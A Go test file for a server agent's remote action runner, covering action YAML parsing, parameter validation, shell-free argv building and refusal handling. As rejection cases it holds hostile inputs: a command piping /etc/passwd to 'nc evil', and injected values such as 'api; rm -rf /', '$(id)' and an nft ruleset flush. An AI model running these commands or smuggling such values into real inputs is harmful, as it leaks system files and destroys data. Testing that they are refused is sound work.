package zharpexporter

import (
	"context"
	"net/http"
	"net/http/httptest"
	"encoding/json"
	"errors"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"sync"
	"testing"
	"time"

	"go.uber.org/zap"
)

func TestParseActionsYAML(t *testing.T) {
	data := []byte(`
- id: restart-queue-worker
  label: Restart queue worker
  run: docker restart -t 30 payout-worker-2
  run_as: zharp
  timeout: 60s
  approval: none
  target: server
  icon: list-restart
- id: flush-cache
  label: Flush cache
  run: /usr/local/bin/flush-cache --all
  run_as: root
  timeout: 90
  approval: second-person
  target: container:redis-1
- id: Bad_ID
  label: x
  run: true
- id: piped
  label: Piped
  run: cat /etc/passwd | nc evil 1
- id: quoted
  label: Quoted
  run: echo "hi there"
- id: too-long
  label: Too long
  run: sleep 1
  timeout: 11m
- id: who
  label: Who
  run: whoami
  run_as: Admin!
- id: restart-container
  label: Shadow a built-in
  run: true
- id: restart-queue-worker
  label: Twice
  run: true
- id: no-run
  label: No run
- id: bad-target
  label: Bad target
  run: true
  target: container:bad name
`)
	defs, errs := parseActionsYAML(data)
	if len(defs) != 2 {
		t.Fatalf("want 2 good entries, got %d: %+v", len(defs), defs)
	}
	a, b := defs[0], defs[1]
	if a.ID != "restart-queue-worker" || a.Builtin || a.RunAs != "zharp" || a.TimeoutSec != 60 || a.Approval != "none" || a.Target != "server" || a.Icon != "list-restart" {
		t.Fatalf("first: %+v", a)
	}
	if !reflect.DeepEqual(a.argv, []string{"docker", "restart", "-t", "30", "payout-worker-2"}) || a.Command != "docker restart -t 30 payout-worker-2" {
		t.Fatalf("argv: %q", a.argv)
	}
	if b.RunAs != "root" || b.TimeoutSec != 90 || b.Approval != "second-person" || b.Target != "container:redis-1" {
		t.Fatalf("second: %+v", b)
	}
	want := []string{"Bad_ID", "piped", "quoted", "too-long", "who", "restart-container", "used twice", "no-run", "bad-target"}
	joined := strings.Join(errs, "\n")
	if len(errs) != len(want) {
		t.Fatalf("errors: %v", errs)
	}
	for _, w := range want {
		if !strings.Contains(joined, w) {
			t.Errorf("no error mentioning %q in %v", w, errs)
		}
	}
}

func TestParseActionsYAMLEmptyAndBroken(t *testing.T) {
	if defs, errs := parseActionsYAML([]byte(ActionsYAMLExample)); len(defs) != 0 || len(errs) != 0 {
		t.Fatalf("example file: %v %v", defs, errs)
	}
	if defs, errs := parseActionsYAML(nil); len(defs) != 0 || len(errs) != 0 {
		t.Fatalf("empty: %v %v", defs, errs)
	}
	if _, errs := parseActionsYAML([]byte("id: not-a-list\n")); len(errs) != 1 {
		t.Fatalf("not a list: %v", errs)
	}
}

func TestRegistryReloadAndBlock(t *testing.T) {
	dir := t.TempDir()
	file := filepath.Join(dir, "actions.yaml")
	_ = os.WriteFile(file, []byte("- id: hello\n  label: Hello\n  run: echo hello\n- id: x\n  label: bad\n  run: y\n"), 0o644)
	r := newActionRegistry(file)
	now := time.Date(2026, 12, 8, 10, 0, 0, 0, time.UTC)
	r.reload(now)

	off := r.block(false)
	if off.Enabled || len(off.List) != 0 || off.File != file {
		t.Fatalf("disabled block: %+v", off)
	}
	on := r.block(true)
	if !on.Enabled || len(on.List) != len(builtinActions)+1 || on.Error == nil || !strings.Contains(*on.Error, "entry 2") || on.ReadAt == nil || on.Version != AgentVersion {
		t.Fatalf("enabled block: %+v", on)
	}
	raw, _ := json.Marshal(on)
	for _, k := range []string{`"enabled":true`, `"file":`, `"readAt":`, `"error":`, `"list":`, `"builtin":true`, `"runAs":"root"`, `"timeoutSec":60`, `"approval":"second-person"`, `"command":"Docker API: POST /containers/`, `"id":"restart-service"`} {
		if !strings.Contains(string(raw), k) {
			t.Errorf("block JSON lacks %s: %s", k, raw)
		}
	}
	if _, ok := r.lookup("hello"); !ok {
		t.Fatal("custom action not found")
	}

	// Within the minute: not re-read. After it: re-read.
	_ = os.WriteFile(file, []byte("- id: other\n  label: Other\n  run: echo\n"), 0o644)
	r.reload(now.Add(30 * time.Second))
	if _, ok := r.lookup("hello"); !ok {
		t.Fatal("re-read too early")
	}
	r.reload(now.Add(61 * time.Second))
	if _, ok := r.lookup("other"); !ok {
		t.Fatal("not re-read after a minute")
	}
	if b := r.block(true); b.Error != nil {
		t.Fatalf("error should clear: %v", *b.Error)
	}
}

func builtin(id string) actionDef {
	for _, b := range builtinActions {
		if b.ID == id {
			return b
		}
	}
	panic(id)
}

func TestValidateParams(t *testing.T) {
	ok := []struct {
		id string
		p  map[string]any
	}{
		{"restart-container", map[string]any{"name": "api", "grace": float64(30)}},
		{"restart-container", map[string]any{"name": "web_1.prod-x"}},
		{"stop-container", map[string]any{"name": "api", "grace": float64(0)}},
		{"stop-container", map[string]any{"name": "api", "grace": float64(600)}},
		{"stop-container", map[string]any{"name": "api", "grace": "45"}},
		{"kill-container", map[string]any{"name": "api", "extra": "ignored"}},
		{"restart-deployment", map[string]any{"name": "checkout", "namespace": "prod"}},
		{"delete-pod", map[string]any{"name": "checkout-7d9f-abc12"}},
		{"block-ips", map[string]any{"ips": []any{"203.0.113.7", "2001:db8::1", "198.51.100.0/24"}}},
		{"block-ips", map[string]any{"ips": "203.0.113.7, 203.0.113.8"}},
		{"isolate-server", nil},
	}
	for _, c := range ok {
		if _, err := validateParams(builtin(c.id), c.p); err != nil {
			t.Errorf("%s %v: %v", c.id, c.p, err)
		}
	}
	bad := []struct {
		id string
		p  map[string]any
	}{
		{"restart-container", map[string]any{}},
		{"restart-container", map[string]any{"name": "-rm"}},
		{"restart-container", map[string]any{"name": "api; rm -rf /"}},
		{"restart-container", map[string]any{"name": "a b"}},
		{"restart-container", map[string]any{"name": "$(id)"}},
		{"restart-container", map[string]any{"name": strings.Repeat("a", 129)}},
		{"restart-container", map[string]any{"name": float64(3)}},
		{"restart-container", map[string]any{"name": "api", "grace": float64(601)}},
		{"restart-container", map[string]any{"name": "api", "grace": float64(-1)}},
		{"restart-container", map[string]any{"name": "api", "grace": 1.5}},
		{"restart-container", map[string]any{"name": "api", "grace": "30s"}},
		{"restart-deployment", map[string]any{"name": "Checkout"}},
		{"restart-deployment", map[string]any{"name": "checkout", "namespace": "Prod"}},
		{"restart-deployment", map[string]any{"name": "checkout", "namespace": "a.b"}},
		{"restart-deployment", map[string]any{"name": "checkout", "namespace": strings.Repeat("a", 64)}},
		{"delete-pod", map[string]any{"name": "pod -n kube-system"}},
		{"block-ips", map[string]any{}},
		{"block-ips", map[string]any{"ips": []any{"1.2.3"}}},
		{"block-ips", map[string]any{"ips": []any{"1.2.3.4 }; flush ruleset"}}},
		{"block-ips", map[string]any{"ips": []any{"0.0.0.0/0"}}},
		{"block-ips", map[string]any{"ips": []any{"10.0.0.0/7"}}},
		{"block-ips", map[string]any{"ips": []any{"127.0.0.1"}}},
		{"block-ips", map[string]any{"ips": []any{float64(1)}}},
	}
	for _, c := range bad {
		if _, err := validateParams(builtin(c.id), c.p); err == nil {
			t.Errorf("%s %v: accepted", c.id, c.p)
		}
	}
	p, _ := validateParams(builtin("restart-deployment"), map[string]any{"name": "checkout"})
	if p.Namespace != "default" {
		t.Fatalf("namespace default: %q", p.Namespace)
	}
	p, _ = validateParams(builtin("block-ips"), map[string]any{"ips": []any{"::ffff:203.0.113.9", "198.51.100.77/24"}})
	if !reflect.DeepEqual(p.IPs, []string{"203.0.113.9", "198.51.100.0/24"}) {
		t.Fatalf("canonical: %v", p.IPs)
	}
}

func TestBuildArgvNoShell(t *testing.T) {
	self, nft := "/usr/local/bin/zharp-collector", "/usr/sbin/nft"
	cases := []struct {
		id   string
		p    actionParams
		want []string
	}{
		{"restart-service", actionParams{Name: "nginx.service"}, []string{"sudo", "-n", self, "actions", "root-service", "restart", "nginx.service"}},
		{"stop-service", actionParams{Name: "worker@2.service"}, []string{"sudo", "-n", self, "actions", "root-service", "stop", "worker@2.service"}},
		{"start-service", actionParams{Name: "nginx.service"}, []string{"sudo", "-n", self, "actions", "root-service", "start", "nginx.service"}},
		{"block-ips", actionParams{IPs: []string{"203.0.113.7", "2001:db8::1"}, BlockHours: 24}, []string{"sudo", "-n", self, "actions", "root-block", "--hours=24", "203.0.113.7", "2001:db8::1"}},
		{"isolate-server", actionParams{}, []string{"sudo", "-n", nft, "-f", "/etc/zharp/isolate.nft"}},
		{"release-isolation", actionParams{}, []string{"sudo", "-n", nft, "delete", "table", "inet", "zharp_isolate"}},
	}
	for _, c := range cases {
		got, err := buildArgv(builtin(c.id), c.p, self, nft)
		if err != nil || !reflect.DeepEqual(got, c.want) {
			t.Errorf("%s: %q %v", c.id, got, err)
		}
		for _, a := range got {
			if a == "sh" || a == "bash" || a == "-c" {
				t.Errorf("%s runs through a shell: %q", c.id, got)
			}
		}
	}
	for _, id := range []string{"restart-container", "kill-container", "restart-deployment", "delete-pod"} {
		if got, err := buildArgv(builtin(id), actionParams{Name: "api"}, self, nft); err == nil {
			t.Errorf("%s execs %q; it should go through the API", id, got)
		}
	}
	defs, _ := parseActionsYAML([]byte("- id: as-me\n  label: a\n  run: /opt/x.sh --now\n  run_as: zharp\n- id: as-root\n  label: b\n  run: systemctl restart nginx\n  run_as: root\n- id: default-user\n  label: c\n  run: /opt/y.sh\n"))
	if got, _ := buildArgv(defs[0], actionParams{}, self, nft); !reflect.DeepEqual(got, []string{"/opt/x.sh", "--now"}) {
		t.Errorf("custom: %q", got)
	}
	if got, _ := buildArgv(defs[1], actionParams{}, self, nft); !reflect.DeepEqual(got, []string{"sudo", "-n", self, "actions", "root-run", "as-root"}) {
		t.Errorf("custom root: %q", got)
	}
	if defs[2].RunAs != ActionsUser {
		t.Errorf("default run_as: %q", defs[2].RunAs)
	}
	if got, _ := buildArgv(defs[2], actionParams{}, self, nft); !reflect.DeepEqual(got, []string{"sudo", "-n", self, "actions", "root-run", "default-user"}) {
		t.Errorf("custom zharp-actions: %q", got)
	}
	if got := RootBlockArgv(nft, "deny", []string{"1.2.3.4", "5.6.7.0/24"}); !reflect.DeepEqual(got, []string{nft, "add", "element", "inet", "zharp", "deny", "{", "1.2.3.4,", "5.6.7.0/24", "}"}) {
		t.Errorf("root block: %q", got)
	}
	v4, v6 := SplitIPFamilies([]string{"1.2.3.4", "2001:db8::/48", "5.6.7.0/24"})
	if !reflect.DeepEqual(v4, []string{"1.2.3.4", "5.6.7.0/24"}) || !reflect.DeepEqual(v6, []string{"2001:db8::/48"}) {
		t.Errorf("families: %v %v", v4, v6)
	}
}

// fakeExec records every argv it runs, and serves a fake Docker Engine and Kubernetes API that
// record their calls in the same list as {"docker", verb, name} and {"kubectl", verb, name}.
// inspect is the container's inspect JSON (`[]` = no such container); fail makes every command
// and every Docker operation fail.
type fakeExec struct {
	mu      sync.Mutex
	calls   [][]string
	inspect string
	fail    bool
}

func (f *fakeExec) record(c []string) {
	f.mu.Lock()
	f.calls = append(f.calls, c)
	f.mu.Unlock()
}

func (f *fakeExec) run(_ context.Context, argv []string, _ bool, _ int) ([]byte, int, error) {
	f.record(argv)
	if f.fail {
		return []byte("Error: it failed\n"), 1, errors.New("exit status 1")
	}
	return []byte(argv[len(argv)-1] + "\n"), 0, nil
}

// docker is a fake Docker Engine API.
func (f *fakeExec) docker(t *testing.T) *dockerAPI {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		parts := strings.Split(strings.Trim(r.URL.Path, "/"), "/")
		if len(parts) != 3 || parts[0] != "containers" {
			http.NotFound(w, r)
			return
		}
		name, verb := parts[1], parts[2]
		inspect := strings.TrimSpace(f.inspect)
		if inspect == "" {
			inspect = `{"Config":{},"State":{"Status":"running"}}`
		}
		if strings.HasPrefix(inspect, "[") {
			var list []json.RawMessage
			_ = json.Unmarshal([]byte(inspect), &list)
			if len(list) == 0 {
				inspect = ""
			} else {
				inspect = string(list[0])
			}
		}
		switch verb {
		case "json":
			if inspect == "" {
				w.WriteHeader(404)
				_, _ = w.Write([]byte(`{"message":"No such container: ` + name + `"}`))
				return
			}
			_, _ = w.Write([]byte(inspect))
			return
		case "logs":
			w.Header().Set("Content-Type", "application/vnd.docker.multiplexed-stream")
			for _, l := range []string{"booting\n", "\n", "listening on :8080\n"} {
				hdr := []byte{1, 0, 0, 0, 0, 0, 0, byte(len(l))}
				_, _ = w.Write(append(hdr, l...))
			}
			return
		}
		c := []string{"docker", verb}
		if t := r.URL.Query().Get("t"); t != "" {
			c = append(c, "-t", t)
		}
		if sig := r.URL.Query().Get("signal"); sig != "" {
			c = append(c, "--signal", sig)
		}
		f.record(append(c, name))
		if f.fail {
			w.WriteHeader(404)
			_, _ = w.Write([]byte(`{"message":"No such container: ` + name + `"}`))
			return
		}
		w.WriteHeader(204)
	}))
	t.Cleanup(srv.Close)
	return &dockerAPI{base: srv.URL, hc: srv.Client()}
}

// kube is a fake Kubernetes API.
func (f *fakeExec) kube(t *testing.T) k8sLoader {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		parts := strings.Split(strings.Trim(r.URL.Path, "/"), "/")
		f.record([]string{"kubectl", strings.ToLower(r.Method), parts[len(parts)-1], r.Header.Get("Authorization")})
		if f.fail {
			w.WriteHeader(404)
			_, _ = w.Write([]byte(`{"kind":"Status","message":"not found"}`))
			return
		}
		_, _ = w.Write([]byte(`{}`))
	}))
	t.Cleanup(srv.Close)
	return func() (*k8sAPI, error) {
		return &k8sAPI{base: srv.URL, hc: srv.Client(), token: func(context.Context) (string, error) { return "tok", nil }}, nil
	}
}

func (f *fakeExec) count(verb string) int {
	f.mu.Lock()
	defer f.mu.Unlock()
	n := 0
	for _, c := range f.calls {
		if len(c) > 1 && c[1] == verb {
			n++
		}
	}
	return n
}

// useFakes points a runner at fe for everything it would run or call.
func useFakes(t *testing.T, a *actionRunner, fe *fakeExec) {
	a.exec = fe.run
	a.docker = fe.docker(t)
	a.k8sLoad = fe.kube(t)
	a.systemd = func() bool { return false }
	a.settle = 0
	// No real CPU or memory readings (and no waiting for them) unless a test sets a reader.
	a.metrics, a.metricsSettle = nil, 0
	a.keyFile = filepath.Join(t.TempDir(), "actions-key")
}

func testRunner(t *testing.T, enabled bool, fe *fakeExec) (*actionRunner, time.Time) {
	t.Helper()
	old := actionsSupported
	actionsSupported = func() bool { return true }
	t.Cleanup(func() { actionsSupported = old })
	now := time.Date(2026, 12, 8, 10, 0, 0, 0, time.UTC)
	dir := t.TempDir()
	a := newActionRunner(&Config{
		APIKey: "test-key", ActionsFile: filepath.Join(dir, "none.yaml"), ActionsPublicKey: testPubB64(),
		ActionsStateFile: filepath.Join(dir, "state.json"), ActionsLogFile: filepath.Join(dir, "actions.log"),
	}, zap.NewNop(), "host-1")
	a.setIdentity(testServerID, testWorkspaceID)
	a.enabled = func() bool { return enabled }
	useFakes(t, a, fe)
	a.now = func() time.Time { return now }
	a.self, a.nft = "/usr/local/bin/zharp-collector", "/usr/sbin/nft"
	return a, now
}

func TestRefusals(t *testing.T) {
	fe := &fakeExec{}
	a, now := testRunner(t, true, fe)
	queued := now.Add(-10 * time.Second).Format(time.RFC3339)
	cases := []struct {
		run  actionRun
		want string
	}{
		{actionRun{RunID: 1, ActionID: "restart-container", Params: map[string]any{"name": "api"}, QueuedAt: now.Add(-3 * time.Minute).Format(time.RFC3339)}, "older than 2 minutes"},
		{actionRun{RunID: 2, ActionID: "restart-container", Params: map[string]any{"name": "api"}}, "queue time"},
		{actionRun{RunID: 3, ActionID: "rm-rf", QueuedAt: queued}, "no action"},
		{actionRun{RunID: 4, ActionID: "restart-container", Params: map[string]any{"name": "api;id"}, QueuedAt: queued}, "Bad parameters"},
	}
	for _, c := range cases {
		r := a.execute(sr(a, c.run))
		if r.Status != "refused" || !strings.Contains(r.Error, c.want) || r.ExitCode != nil || len(r.Steps) != 1 {
			t.Errorf("run %d: %+v", c.run.RunID, r)
		}
	}
	if len(fe.calls) != 0 {
		t.Fatalf("refused runs executed something: %q", fe.calls)
	}

	off, now2 := testRunner(t, false, fe)
	r := off.execute(sr(off, actionRun{RunID: 5, ActionID: "restart-container", Params: map[string]any{"name": "api"}, QueuedAt: now2.Format(time.RFC3339)}))
	if r.Status != "refused" || !strings.Contains(r.Error, "turned off") {
		t.Fatalf("disabled: %+v", r)
	}

	actionsSupported = func() bool { return false }
	r = a.execute(sr(a, actionRun{RunID: 6, ActionID: "restart-container", Params: map[string]any{"name": "api"}, QueuedAt: queued}))
	if r.Status != "refused" || !strings.Contains(r.Error, "Linux") {
		t.Fatalf("not linux: %+v", r)
	}
	if len(fe.calls) != 0 {
		t.Fatalf("executed: %q", fe.calls)
	}
}

func TestRestartContainerSteps(t *testing.T) {
	fe := &fakeExec{inspect: `[{"Config":{"StopTimeout":25,"StopSignal":"SIGINT","Healthcheck":{"Test":["CMD","curl","-f","localhost"]}},
		"State":{"Status":"running","StartedAt":"2026-12-08T10:00:04.5Z","FinishedAt":"2026-12-08T10:00:04Z","Health":{"Status":"healthy"}}}]`}
	a, now := testRunner(t, true, fe)
	r := a.execute(sr(a, actionRun{RunID: 9, ActionID: "restart-container", Params: map[string]any{"name": "api"}, QueuedAt: now.Format(time.RFC3339)}))
	if r.Status != "succeeded" || r.ExitCode == nil || *r.ExitCode != 0 {
		t.Fatalf("result: %+v", r)
	}
	var restart []string
	for _, c := range fe.calls {
		if c[1] == "restart" {
			restart = c
		}
	}
	if !reflect.DeepEqual(restart, []string{"docker", "restart", "-t", "25", "api"}) {
		t.Fatalf("grace from StopTimeout: %q", restart)
	}
	var texts []string
	for _, s := range r.Steps {
		texts = append(texts, s.Text)
	}
	if !reflect.DeepEqual(texts, []string{"Sent SIGINT to api (SIGKILL after 25 s)", "Stopped after 4 s", "Started", "Healthy"}) {
		t.Fatalf("steps: %q", texts)
	}
	if r.Steps[1].At != "2026-12-08T10:00:04.000Z" || r.Steps[2].At != "2026-12-08T10:00:04.500Z" {
		t.Fatalf("step times from docker: %+v", r.Steps)
	}
	if !reflect.DeepEqual(r.LogLines, []string{"booting", "listening on :8080"}) {
		t.Fatalf("log lines: %q", r.LogLines)
	}
}

func TestFailedRunAndOnce(t *testing.T) {
	fe := &fakeExec{fail: true, inspect: `[]`}
	a, now := testRunner(t, true, fe)
	r := a.execute(sr(a, actionRun{RunID: 10, ActionID: "kill-container", Params: map[string]any{"name": "api"}, QueuedAt: now.Format(time.RFC3339)}))
	if r.Status != "failed" || r.ExitCode != nil || !strings.Contains(r.Error, "No such container") {
		t.Fatalf("failed: %+v", r)
	}

	// The same run id handed over twice (two polls) runs once.
	fe2 := &fakeExec{}
	b, now := testRunner(t, true, fe2)
	var mu sync.Mutex
	var got []actionResult
	b.send = func(_ context.Context, r actionResult) error {
		mu.Lock()
		got = append(got, r)
		mu.Unlock()
		return nil
	}
	run := sr(b, actionRun{RunID: 11, ActionID: "delete-pod", Params: map[string]any{"name": "web-1"}, QueuedAt: now.Format(time.RFC3339)})
	b.accept(context.Background(), []actionRun{run})
	b.accept(context.Background(), []actionRun{run, run})
	deadline := time.Now().Add(2 * time.Second)
	for time.Now().Before(deadline) {
		mu.Lock()
		n := len(got)
		mu.Unlock()
		if n > 0 {
			break
		}
		time.Sleep(20 * time.Millisecond)
	}
	time.Sleep(100 * time.Millisecond)
	mu.Lock()
	defer mu.Unlock()
	if len(got) != 1 || fe2.count("delete") != 1 || got[0].Status != "succeeded" || got[0].Hostname != "host-1" {
		t.Fatalf("ran %d times, results %+v", fe2.count("delete"), got)
	}
}

func TestResultRetried(t *testing.T) {
	a, _ := testRunner(t, true, &fakeExec{})
	fails := 1
	var sent []int64
	a.send = func(_ context.Context, r actionResult) error {
		if fails > 0 {
			fails--
			return errors.New("offline")
		}
		sent = append(sent, r.RunID)
		return nil
	}
	a.deliver(context.Background(), actionResult{RunID: 7})
	if len(sent) != 0 || len(a.pending) != 1 {
		t.Fatalf("should be pending: %v %v", sent, a.pending)
	}
	a.flush(context.Background())
	if !reflect.DeepEqual(sent, []int64{7}) || len(a.pending) != 0 {
		t.Fatalf("not retried: %v %v", sent, a.pending)
	}
}

func TestOutputLimits(t *testing.T) {
	b := &limitBuffer{tail: true, limit: 8}
	_, _ = b.Write([]byte("hello "))
	_, _ = b.Write([]byte("world!"))
	if b.buf.String() != "o world!" {
		t.Fatalf("tail: %q", b.buf.String())
	}
	h := &limitBuffer{limit: 5}
	_, _ = h.Write([]byte("abc"))
	_, _ = h.Write([]byte("defgh"))
	if h.buf.String() != "abcde" {
		t.Fatalf("head: %q", h.buf.String())
	}
	if s := tailUTF8([]byte("ééé"), 3); s != "é" {
		t.Fatalf("utf8: %q", s)
	}
}
